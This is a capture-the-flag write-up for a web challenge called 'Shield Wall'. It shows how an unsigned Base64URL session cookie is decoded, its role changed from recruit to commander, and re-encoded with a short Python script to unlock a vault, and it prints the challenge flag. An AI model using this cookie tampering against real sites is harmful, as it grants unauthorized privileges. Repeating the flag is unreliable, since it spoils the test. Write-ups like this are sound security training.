> [← All write-ups](../README.md)

# 9. Shield Wall (Web)

**Flag:** `U7{unsigned_means_untrusted_4adfb8645b}`

### Reconnaissance

I opened Shield Wall and tried accessing the vault, but the server rejected me because my role was `recruit`.

The response was:

```json
{"error":"The vault does not open for a recruit."}
```

### Cookie Inspection

I checked the cookie and found a Base64URL-encoded payload containing the username and role.

Original payload:

```text
eyJ1c2VyIjoicmVjcnVpdCIsInJvbGUiOiJyZWNydWl0In0
```

After decoding it, I got:

```json
{"user":"recruit","role":"recruit"}
```

### Exploitation

I changed the role to `commander` while keeping the username as `recruit`.

```json
{"user":"recruit","role":"commander"}
```

I used Python to encode the modified JSON back into Base64URL.

```python
import base64
import json

data = {"user": "recruit", "role": "commander"}

encoded = base64.urlsafe_b64encode(
    json.dumps(data, separators=(",", ":")).encode()
).decode().rstrip("=")

print("Modified payload:", encoded)
```

The modified payload was:

```text
eyJ1c2VyIjoicmVjcnVpdCIsInJvbGUiOiJjb21tYW5kZXIifQ
```

After using the modified payload, I was able to access the vault and retrieve the flag.

### Flag

`U7{unsigned_means_untrusted_4adfb8645b}`

### Tools Used

- Web browser
- Browser Developer Tools
- Python
- Base64URL encoding

### Conclusion

I decoded the cookie, changed the role from `recruit` to `commander`, and encoded it again. Using the modified payload allowed me to open the vault and retrieve the flag.
